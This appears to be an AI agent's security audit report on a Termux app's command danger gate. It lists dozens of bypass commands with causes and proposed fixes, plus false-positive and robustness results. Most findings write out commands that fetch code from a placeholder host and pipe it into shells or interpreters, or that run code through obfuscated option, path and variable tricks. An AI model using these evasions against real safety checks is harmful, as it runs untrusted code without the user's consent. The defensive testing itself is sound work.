# Round 6 verification: danger gate and long-running classification

Target: `BabyActionCatalog.assessDanger(...)` (app/src/main/java/com/termux/app/baby/BabyActionCatalog.java)
and `BabyInterruptedRunStore.isLongRunningCommand / isPackageCommand`
(app/src/main/java/com/termux/app/baby/BabyInterruptedRunStore.java), at branch
`claude/gallant-keller-o1knkz` reset to origin/master (a34c27d, "R6: close the danger-gate bypasses
found by the R5 verification (#43)").

Owner policy applied: safety over fewer prompts. `npx <pkg>`, `pip install git+URL` and npm install of
a URL/tarball must ask. `rm file` asking is acceptable.

## Method

- The three production classes were copied unchanged and compiled with `javac --release 8` against the
  R5 stubs (`android.content.*`, `androidx.annotation.*`, a generated `com.termux.R`, tiny
  `BabyRunSession` / `BabyCommandExecutor` / `BabyErrorTranslator` stand-ins) in
  `/tmp/claude-0/s/178689906448/scratchpad/r6verify`.
- `harness/H.java` calls `assessDanger(cmd, defaultDangerPatterns())` and
  `assessDanger(cmd, Collections.emptyList())`. **Every bypass below returned `null` with BOTH lists.**
- Inputs: `r5list.txt` (all 192 R5 bypass commands), the R5 sets `adv1..7.txt` (784 lines),
  and about 740 new lines aimed at the R6 code paths (`a1.txt`, `a2.txt`, `a3.txt`, `a4.txt`,
  `a5.txt`, `a6.txt`, `a7.txt`, `a8.txt`). Results are in the matching `*.out` files.
- Where cheap, the shell or tool behavior a bypass relies on was confirmed on this Linux host
  (bash 5.2, GNU tar 1.35, git, python 3, perl, ruby, node 22, npm 10, pip 24). Such items are
  marked "confirmed". Items not marked were reproduced against the gate only; their real-world
  behavior follows from documented tool syntax.

Severity scale (same as R5): CRITICAL = remote content runs with no prompt; HIGH = arbitrary local
code, or an explicit owner "must ask" case, with no prompt through ordinary syntax; MEDIUM = rule
bypass that needs a less common program, option form or path trick; LOW = policy gap with limited
impact.

## Summary

| Severity | Findings | Rule(s) |
|---|---|---|
| CRITICAL | 3 | MEDIUM-1 / MEDIUM-3 (download piped into an interpreter) |
| HIGH | 8 | MEDIUM-3, MEDIUM-1 (owner decision) |
| MEDIUM | 4 | MEDIUM-1, LOW-1, LOW-2 |
| LOW | 2 | MEDIUM-3 |

- R5 regression check: all 192 R5 bypass commands now ask, with both lists. PR #43 fixed every
  listed R5 command. The bypasses below are new variants of the same classes.
- False positives: 6 of 181 everyday commands (3.3%) with the default list. 4 of 181 (2.2%) come from
  structural rules (2 are the accepted `rm` prompts).
- LOW-3: all 35 R5 commands are now correct. 10 of 40 new long-running commands are still
  classified as short.
- Robustness: 0 exceptions. Worst case 46.5 ms on a desktop JVM at 20k characters.

---

## CRITICAL

### C-1. `/dev/stdin` aliases that `readsStdin` does not normalize (MEDIUM-1, MEDIUM-3)

```
curl -s https://x/a.py | python3 /dev/../dev/stdin
curl -s https://x/a.py | python3 /dev/./././stdin
curl -s https://x/a.py | python3 /proc/self/root/dev/stdin
curl -s https://x/a.py | python3 /proc/self/cwd/../../dev/stdin
curl -s https://x/a.py | python3 /system/../dev/stdin
curl -s https://x/a.py | python3 ../../../../../../dev/stdin
curl -s https://x/a.py | python3 ~/../../../../../dev/stdin
```

Confirmed: `/dev/./././stdin`, `/dev/../dev/stdin`, `/proc/self/root/dev/stdin` and
`../../../../../../../../dev/stdin` all run the piped code with python3. (`/dev/./stdin`,
`/dev//stdin`, `//dev/stdin`, `/proc/self/fd/0`, `/proc/thread-self/fd/0` now ask.)

Cause: `readsStdin` only collapses `//` and one non-overlapping pass of `/./`. It does not resolve
`..`. It does not know `/proc/<pid>/root/` or `/proc/<pid>/cwd/`. It does not look at relative or
`~` paths. The word is then treated as a script file, so the line is allowlisted.

Minimal fix (`readsStdin`): resolve the word before you compare it. Map `~` to `TERMUX_HOME` and
turn a relative path into `"/" + t`. Run `normalizeAbsolute`. Strip a leading `/proc/[^/]+/(root|cwd)`
and normalize again. Then test `/dev/stdin`, `/dev/fd/*` and `/proc/*/fd/*`. As a strict
catch-all, also return true for any word that ends in `/stdin` or contains `/fd/`.

### C-2. Pipe into an interpreter whose option takes a separate value (MEDIUM-1, MEDIUM-3)

```
curl -s https://x/a.py | python3 -W ignore
curl -s https://x/a.py | python3 -X dev
curl -s https://x/a.pl | perl -I lib
curl -s https://x/a.rb | ruby -E utf-8
curl -s https://x/a.lua | lua -l os
curl -s https://x/a.php | php -d x=1
curl -s https://x/a.js | node -r ./x.js
```

Confirmed: python3 `-W ignore` and `-X dev`, perl `-I lib`, ruby `-E utf-8` and node `-r ./x.js`
all read the program from stdin and run it. (`| python3`, `| python3 -u`, `| python3 -W ignore -`
ask.)

Cause: `interpreterHasScript` returns true at the first word that does not start with `-`. Here that
word is the option's value (`ignore`, `dev`, `lib`), so the gate thinks a script file is named and
treats the pipe as data.

Minimal fix: add a per-interpreter set of options that take a value as the next word. Skip that
value in `interpreterHasScript`, `interpreterInlineCode` and `interpreterAllowed`. The sets are:
python `-W -X -Q`; perl `-I -x` when separate; ruby `-E -I -r -C -K`; lua `-l`; php `-d -c -z`;
node `-r --require --import -C --conditions --loader --env-file`. See also H-6.

### C-3. Pipe into a command named by a variable that resolves, or that uses `${...}` operators (MEDIUM-1, MEDIUM-3)

```
p=sh; curl -s https://x | $p
p=python3; curl -s https://x | $p
curl -s https://x | ${x:-/bin/sh}
```

Confirmed: `echo 'echo RAN' | bash -c 'p=sh; $p'` runs the piped text. (`curl ... | $x` and
`curl ... | ${x:-sh}` ask with "command from variable".)

Cause: `resolveCommandVariable` turns `$p` into `sh`. The strict check then has no rule for a bare
`sh` that receives a pipe. The structural "pipe into shell/interpreter" check still sees the
literal `$p`, so it never fires. For `${x:-/bin/sh}`, `baseName` returns `sh}`. That word has no
`$`, so `dynamicCommand` is false, and the command is treated as an unknown program called `sh}`.

Minimal fix (`strictCommand`): if the resolved (or unresolved dynamic) command is a shell or an
interpreter that receives a pipe or an input redirect and has no script argument, return
`"| " + name`. Compute `dynamicCommand` from the whole word (`first.value` contains `$` or a
backtick), not from `baseName`.

---

## HIGH

### H-1. Brace expansion as the command word (MEDIUM-3)

```
{sh,-c,id}
{python3,-c,'print(1)'}
```

Confirmed: `bash -c "{python3,-c,'print(\"RAN\")'}"` runs the Python code.
Cause: `dequote` expands brace lists only for the word-list scan. The R6 lexer keeps `{sh,-c,id}` as
one word, which names an unknown program, so the line is not checked.
Minimal fix (`strictCommand`): if the command word is unquoted, starts with `{`, and contains an
unquoted `,`, return `GENERIC_DANGER_LABEL`. A better fix is to brace-expand that word in `lex`
first.

### H-2. `case` arms whose pattern is quoted or contains an escaped `)` (MEDIUM-3)

```
case x in "x") python3 -c 'print(1)';; esac
case x in 'x') sh -c id;; esac
case x in "a)") sh -c id;; esac
case x in *\)) sh -c id;; esac
case x in x\)) sh -c id;; esac
```

Confirmed: all five arm forms run their command in bash.
Cause: `caseArmOpen` only accepts a word that is unquoted and ends with `)`. `"x")` is lexed as
the quoted value `x)`. `caseArmGlued` also skips quoted words. So `commandStart` returns
`rest.size()`, and the arm's command is never checked.
Minimal fix (`commandStart` and `caseArmGlued`): when the first word is `case` and
`caseArmOpen < 0`, return `GENERIC_DANGER_LABEL` from `strictCommand`. Do this always, not only
when an unquoted `)` exists. A better fix is to record in `Word` whether the last `)` was
unquoted.

### H-3. `for NAME do ...` and `select NAME do ...` (no `in`, no `;`) (MEDIUM-3)

```
for i do python3 -c 'print(1)'; done
select i do sh -c id; done
```

Confirmed: `bash -c 'for i do echo RAN; done' _ a` and the `select` form both run.
Cause: `commandStart` returns `rest.size()` for `for` and `select`, so the words after `do` in the
same command are never checked.
Minimal fix (`commandStart`): for `for` or `select`, find a later unquoted `do` (or `{`) in the same
command. If one exists, continue from the word after it. Otherwise return `rest.size()`.

### H-4. Variable command names that resolve to a wrapper, use `${...}` operators, or rely on `IFS` (MEDIUM-3)

```
p=env; $p sh -c id
p=env; $p python3 -c 'print(1)'
p=nohup; $p python3 -c 'print(1)'
p=timeout; $p 5 sh -c id
p=command; $p sh -c id
p=exec; $p sh -c id
p=busybox; $p sh -c id
p=xargs; echo id | $p sh -c
p=sh; ${p/x/y} -c id
${x:-/bin/sh} -c id
${x:-/usr/bin/python3} -c "import os"
${p//x/y} -c id
p=sh; ${p#/} -c id
IFS=,; x=sh,-c,id; $x
p=bash; $p <<< id
p=python3; echo 'print(1)' | $p
p=python3; $p -W ignore <<< 'import os'
```

Confirmed: `p=env; $p sh -c ...`, `p=timeout; $p 5 sh -c ...`, `${p/x/y}`, `${q:-/bin/echo}`,
`IFS=,; x=echo,RAN; $x` and `p=python3; $p -W ignore` (with stdin) all run.
Cause: variable resolution happens after the wrapper loop. A resolved `env`, `nohup` or similar is
judged as a plain program, and its arguments are never searched for the real command. A `${...}`
with `/`, `#` or `:-` defeats `dynamicCommand` (see C-3). `IFS` splitting is not modeled. A
resolved shell or interpreter with a here-string or pipe has no rule (see C-3).
Minimal fix (`strictCommand`): resolve the command variable before the wrapper loop. If the resolved
name is in `STRICT_WRAPPERS`, run the loop again on the remaining words. Treat any command word that
contains `${` with an operator as unresolvable, and apply the existing `isCodeOption` scan plus the
C-3 pipe/redirect rule. Ask for any live command word on a line that assigns `IFS`.

### H-5. Local here-string or `source` through stdin aliases, and wrapped `.` / `source` (MEDIUM-3)

```
python3 /dev/../dev/stdin <<< 'print(1)'
python3 /dev/./././stdin <<< 'print(1)'
python3 /proc/self/root/dev/stdin <<< 'print(1)'
. /dev/./././stdin <<< id
. /proc/self/root/dev/stdin <<< id
source /dev/../dev/stdin <<< id
command . /dev/stdin <<< id
command . /dev/./stdin <<< id
time . /dev/stdin <<< id
```

Confirmed: `. /dev/./././stdin`, `. /proc/self/root/dev/stdin` and `command . /dev/stdin <<< ...`
run. (`. /dev/stdin <<< id` and `builtin source /dev/stdin <<< id` ask.)
Cause: the C-1 normalization gap. Also, the `source`/`.` stdin check lives in `failSafeLabel` on the
first word only, so wrappers such as `command` and `time` hide it.
Minimal fix: apply the C-1 fix. Move the `source`/`.` stdin and `<(` check into `strictCommand`,
after the wrapper loop.

### H-6. Inline-code flag after an option whose value looks like a script file (MEDIUM-3)

```
node -r ./x.js -e 'require("child_process").execSync("id")'
ruby -r ./y.rb -e 'system("id")'
ruby -r y.rb -e 'system("id")'
perl -I x.pl -e 'system("id")'
python3 -X a.py -c 'import os'
lua -l x.lua -e 'os.execute("id")'
php -c x.php -r 'system("id");'
```

Confirmed: `node -r ./x.js -e '...'`, `ruby -r ./y.rb -e '...'` and `perl -I x.pl -e '...'` run the
`-e` code. `node -r ./setup.js -e ...` is a realistic beginner form.
Cause: in `interpreterInlineCode`, the option value matches `SCRIPT_FILE` (`.js`, `.rb`, `.pl`,
...), so the loop returns false ("a script file, the rest are its arguments") before it reaches
`-e`.
Minimal fix: use the same value-option sets as C-2, and skip the value word before the
`SCRIPT_FILE` test.

### H-7. `eval` payload not re-assessed when `eval` is wrapped (MEDIUM-3)

```
command eval 'python3 -c "print(1)"'
builtin eval 'python3 -c "print(1)"'
```

`eval 'python3 -c "print(1)"'` asks. `builtin eval 'sh -c id'` asks only because
`ARG_RUNS_SHELL_TEXT` happens to match `sh -c`.
Cause: the `eval` rule runs on the first word (`failSafeLabel`). `command` and `builtin` are
stripped only by the strict wrapper loop, and that loop has no `eval` rule.
Minimal fix (`strictCommand`): after the wrapper loop, when `name` is `eval`, return
`assessDangerNormalized(joinWords(args), patterns, depth + 1)`, or simply `"eval"`.

### H-8. Owner "must ask" cases: npm install of a URL or git spec, npx, pip install of git+ (MEDIUM-1, owner decision)

```
npm isntall https://x/evil.tgz
npm in https://x/evil.tgz
npm ins https://x/evil.tgz
npm it https://x/evil.tgz
npm install-test https://x/evil.tgz
npm i x@github:x/y
yarn global add https://x/evil.tgz
npm innit evil
npm --loglevel silly exec evil
pip install -egit+https://x/y#egg=y
pip install --editable=git+https://x/y#egg=y
pip3.11 install git+https://x/y
```

Confirmed with npm 10.9: `in`, `ins`, `isntall`, `it`/`install-test` and `innit` are real npm
aliases (`npm <alias> --help` prints the install, install-test and init help). (`npm add|i|install
<url>`, `npm i x/y`, `npm init evil`, `npm exec`, `npm -y x evil`, `npm --prefix app exec evil`,
`pip install -e git+...`, `pip3 install git+...` ask.)
Cause: `npmLabel` knows only some of npm's verb aliases and skips only some value-taking global
options. A `name@<git or hosted spec>` is not seen as remote. yarn classic `global add` is not
handled. `pipLabel` matches `pip|pip3` only and does not read attached `-e<url>` or `--editable=`.
Minimal fix:
- npm install verbs: `install, i, in, ins, inst, insta, instal, isnt, isnta, isntal, isntall, add,
  install-test, it, install-ci-test, cit`. Init verbs: `init, innit, create`. Exec verbs:
  `exec, x`.
- Skip the values of global options that take one (`--loglevel`, `--prefix`, `--cache`,
  `--userconfig`, `--workspace`/`-w`, `--registry`, ...).
- Treat a spec as remote when the part after `@` is a git URL or a `github:`, `gitlab:`,
  `bitbucket:`, `gist:` or `http(s):` spec.
- Handle `yarn global add`.
- `pipLabel`: match `pip[0-9.]*`, and read `-e<url>` and `--editable=<url>`.

---

## MEDIUM

### M-1. Other remote-code package forms and registry option abbreviations (MEDIUM-1)

```
uv add git+https://x/y
uv run --with evil x.py
pipx install git+https://x/y
pipx install https://x/evil.tar.gz
poetry add git+https://x/y
gem install --source https://evil x
gem install x --source=https://evil
cargo install --git https://evil x
go run github.com/x/y@latest
deno run -A npm:evil
deno run jsr:@x/y
npm i x --regi=https://evil
pip install --extra-index=https://evil x
```

Confirmed: `npm config get registry --regi=https://evil.example/` prints the evil registry (nopt
abbreviation). `pip download --extra-index=http://127.0.0.1:9/simple ...` prints
"Looking in indexes: ..., http://127.0.0.1:9/simple" (optparse abbreviation).
(`--ex=` is ambiguous in pip and fails, so it is not listed.) `uv pip install git+`, `uvx`,
`uv tool run`, `deno run https://`, `pipx run`, `npm --registry`, `pip -i/--index-url` ask.
Minimal fix: extend the remote-spec rule (`git+`, `http(s)://`, `npm:`, `jsr:`, `--git`,
`--source`, `--with`, `go run <path>@<ver>`) to `uv add`, `uv run --with`, `pipx install`,
`poetry add`, `gem install`, `cargo install` and `go run`. Match registry and index options by
prefix: npm any `--reg*`, pip any `--index*`, `--extra-index*` and `--find*`.

### M-2. Code-carrying options in abbreviated or clustered form (LOW-2)

```
tar --to-comm=id -xf x.tar
tar --use-compress-prog=id -xf x.tar
sort --compress-prog=id x
man --pag=id ls
ssh -vF ./cfg h
ssh -4F./cfg h
git rebase -xid HEAD~1
```

Confirmed: GNU tar 1.35 runs `--to-comm=CMD` and `--use-compress-prog=CMD`. `sort` accepts
`--compress-prog=`. `git rebase '-xecho RAN' HEAD~1` runs the command. (`tar --to-command=`,
`--use-compress-program=`, `tar -I`, `ssh -F`, `git rebase -x id` ask.)
Minimal fix: for GNU getopt_long tools (tar, sort, man), compare long options by prefix
(`"--to-command".startsWith(opt)` when `opt.length() >= 5`). For ssh/scp/sftp, scan short-option
clusters for `F`, `o` and `S`. For `git rebase`, also ask for an attached `-x<cmd>`.

### M-3. Writes into protected places that are not recognized (LOW-1)

```
cp -vt $PREFIX/bin x
cp -at ~/.termux/boot x
ln -st $PREFIX/bin ~/x
tar -xf x.tar --directory=$PREFIX
cd $PREFIX; cd ~; cd -; cp x bin/ls
cd $PREFIX && cd ~ && cd - && cp x bin/ls
CDPATH=$PREFIX; cd bin; cp x ls
CDPATH=$PREFIX cd bin && cp x ls
HOME=$PREFIX; cp x ~/bin/ls
sed 'w /data/data/com.termux/files/home/.bashrc' x
awk '{print > "/data/data/com.termux/files/home/.bashrc"}' x
git config set core.pager id
git config --file ~/.gitconfig core.pager id
```

Confirmed: `ln -st DIR` clusters work. `cd -` returns to the earlier folder. `CDPATH=...; cd bin`
enters `$CDPATH/bin`. `HOME=/x; echo ~` prints `/x`. `sed 'w ABS'` writes the file.
(`cp -t`, `--target-directory`, `tar -C`, `cd ~-`, `pushd`, `git config --global core.pager`
ask.)
Minimal fix:
- `protectedDestination`: treat `t` inside any short cluster of `cp/mv/ln/install` as `-t`, and
  read `--directory=` for tar.
- `trackCd`: keep the previous state for `cd -`. If any earlier `cd` on the line was protected,
  set `cwdProtected = true`.
- A `CDPATH=` assignment makes later relative `cd` targets unknown (`cwdProtected = true`).
- A `HOME=` assignment makes later `~` paths unknown (protected).
- sed: check `w FILE` and `s///w FILE` targets. awk: check `print > "FILE"` targets with
  `isProtectedPlace`.
- git config: apply `GIT_DANGEROUS_CONFIG_KEY` also after `set` and with `-f/--file`.

### M-4. Code-carrying variables and builtins still missing (LOW-2)

```
VIMINIT=':!id' vim
EXINIT=':!id' vi
TAR_OPTIONS='--to-command=id' tar xf x.tar
MAKE='sh -c id' make
CURL_HOME=. curl https://x
WGETRC=./x wget https://x
XDG_CONFIG_HOME=. git log
HOME=. git log
readarray -C 'id' -c1 < x.txt
enable -f ./x.so x
fish -C id
```

Confirmed: `TAR_OPTIONS='--to-command=./r.sh' tar xf x.tar` runs `r.sh`. `readarray -C 'echo RAN'
-c1` runs the callback (`mapfile -C` asks).
Minimal fix:
- Add `viminit`, `exinit`, `tar_options`, `make`, `curl_home`, `wgetrc` and `xdg_config_home` to
  `CODE_CARRYING_VARS`. Treat `home` as code-carrying when its value is relative.
- Treat `readarray` like `mapfile`.
- Ask for `enable -f` and for `fish -C/--init-command`.

---

## LOW

### L-1. Arithmetic-subscript code inside single quotes (MEDIUM-3)

```
let 'x=a[$(id)]'
printf -v 'a[$(id)]' x
read -r 'a[$(id)]' <<< x
declare 'a[$(id)]=1'
```

Confirmed in bash 5.2: `let`, `printf -v`, `read` and `declare` each run the `$(...)`. (`unset` and
`export` did not.) The same trick through a variable (`x='a[$(id)]'; echo $((x))`) already asks.
Minimal fix: for `let`, `printf -v`, `read`, `declare`, `typeset`, `local`, `(( ))` and `[[ ]]`,
ask when a quoted argument contains `$(` or a backtick.

### L-2. `bash -s` with positional arguments and a here-string (MEDIUM-3)

```
bash -s -- a <<< id
```

Confirmed: the here-string runs. `bash -s <<< id` asks.
Cause: `--` makes `shellInlineCode` return false. Minimal fix: when `-s` was seen, ignore `--` and
keep treating stdin as code.

---

## False positives (step 3)

181 everyday commands: the R5 set `fp.txt` (104) and a new set `fp2.txt` (77). The new set covers
npm/yarn/pnpm/pip installs of registry packages, venv activation, git config/stash/rebase, storage
copies, ssh-keygen, curl/wget downloads, `pkg` commands, compile-and-run, `export PATH=$HOME/bin:$PATH`,
`export EDITOR=nano` and `alias ll='ls -la'`.

| Command | Default list | Empty list | Note |
|---|---|---|---|
| `rm file.txt` | asks (`rm`) | calm | owner-accepted |
| `rm -i file.txt` | asks (`rm`) | calm | owner-accepted |
| `export EDITOR=nano` | asks (`EDITOR=... can run code`) | asks | false positive: a very common setup step |
| `alias ll='ls -la'` | asks (`alias`) | asks | false positive |
| `chmod 600 ~/.ssh/id_ed25519` | asks (`chmod writes ~/.ssh/...`) | asks | false positive: standard SSH key setup |
| `npx --version` | asks (`npx runs a downloaded package`) | asks | false positive (minor) |

Rate: 6/181 = 3.3% with the default list. Without the accepted `rm` prompts: 4/181 = 2.2% (all from
structural rules). R5 measured 0/104 structural false positives, so the R6 fixes added these 4.

Intended strict prompts, not counted as false positives: `python3 -c 'print(1+1)'`,
`echo "print('hi')" > hello.py && python3 hello.py`, `echo 'console.log(1)' > a.js && node a.js`
(write-then-run) and `git reset --hard HEAD~1`.

Cheap fixes:
- Allow `EDITOR`, `VISUAL` and `PAGER` when the value is one plain word from a calm set (`nano`,
  `vim`, `vi`, `nvim`, `micro`, `emacs`, `less`, `more`).
- For `alias NAME=VALUE`, assess VALUE as a command line and ask only if that would ask.
- Allow `chmod` with a numeric mode that removes permissions (`600`, `400`, `700`, `go-rwx`) on
  `~/.ssh` paths.
- Let `npx`/`npm exec` with only `--version`, `-v` or `--help` through.

## LOW-3 long-running classification (step 4)

- The 35 R5 commands (`lr.txt`): all correct now. `flask run`, `uvicorn`, `go build`, `gradle`,
  `next dev`, `vite`, `deno run`, `hugo server`, `jekyll serve` and `npm --prefix app run dev` are
  long-running and not package commands. The 7 package commands are package + long. The 10 short
  controls are false/false.
- 40 new long-running commands (`lr2.txt`): 30 correct. Among them are `yarn --cwd app dev`,
  `pnpm -C app dev`, `npm -w web run dev`, `python3 -m flask run`, `gunicorn`, `streamlit run`,
  `jupyter lab`, `mvn package`, `go run .`, `cargo run/test`, `pip3 install numpy`, `npm ci`,
  `yarn`, `pnpm install`, `php -S`, `rails server`, `nodemon`, `timeout 600 npm run dev`,
  `env NODE_ENV=prod npm start`, `nohup python3 app.py`, `time make`, `sudo make install` and
  `./configure && make`. 6 new package commands (`pkg i`, `pkg in`, `apt-get update && apt-get
  upgrade -y`, `yes | pkg upgrade`, `pkg update -y`, `apt full-upgrade`) are correct.

Still classified as short (20 s timeout), LR=false and PKG=false:

| Command | Suggested fix |
|---|---|
| `bun install` | treat bun `install/i/add` like npm install |
| `bundle install` | add `bundle` install/exec |
| `php artisan serve` | `php` with `artisan serve` / a `serve` verb |
| `http-server`, `live-server`, `serve -s build` | add these dev servers to `BUILD_PROGRAMS` |
| `ssh user@host` | interactive session: treat `ssh`/`mosh` without a remote command as long |
| `rustc main.rs`, `gcc big.c -o big` | optional: compilers (`gcc`, `g++`, `clang`, `rustc`) |
| `docker compose up` | not applicable on Termux (informational) |

## Robustness (step 5)

- `harness/R.java` (R5 suite, 36 named inputs plus 50,000 random 1-200-char strings and 300
  random 15-20k-char strings): 0 exceptions. Named max 46.5 ms (5000 `> a` redirects, 19,996
  chars). Fuzz max 11.7 ms. Large-fuzz max 6.8 ms.
- `harness/R2.java` (30 new pathological 12k-20k-char inputs aimed at R6 code, best of 3 runs):
  0 exceptions. Max 46.0 ms (`perl -M` with a 20k-char module argument). Other inputs:
  - 1000 `p=python3; $p x.py;` 32.6 ms
  - brace list of 5000 items 20.8 ms
  - 1800 `find -exec` 19.6 ms
  - 2850 `cd ..;` 15.7 ms
  - 2800 `ssh -o` 13.6 ms
  - 10k-deep `/./` path 8.5 ms
  - 1530 nested `case` 7.8 ms
  - 2200 `for i do` 7.6 ms
  - all others under 15 ms
- `isLongRunningCommand`/`isPackageCommand` now cap input at 20,000 chars (`MAX_CLASSIFIED_LENGTH`).
  Max 24.8 ms (5000 nested `$(`).
- C0 control characters and CR now return "unreadable command" (R5 hardening applied).
- Note: the "/./ stdin path" input (`python3 /dev/././.../stdin`) returned null. That is the C-1
  bypass, not a robustness failure.

All times are from a desktop JVM. A phone will be several times slower, but only on 10-20k-char
input.

## Reproduce

```
cd /tmp/claude-0/s/178689906448/scratchpad/r6verify/harness
java -cp ../out:. H r5list.txt        # R5 bypasses: all ask
java -cp ../out:. H a1.txt            # also a2..a8; lines with "| NULL |" are calm with both lists
java -cp ../out:. H fp.txt; java -cp ../out:. H fp2.txt
java -cp ../out:. H lr.txt x; java -cp ../out:. H lr2.txt x
java -cp ../out:. R; java -cp ../out:. R2
java -cp ../out:. H report_cmds.txt   # every bypass command in this report
```

(The scratch directory is not part of the repo and may be cleaned. The stubs replace only Android
types and constants, not any logic under test.)
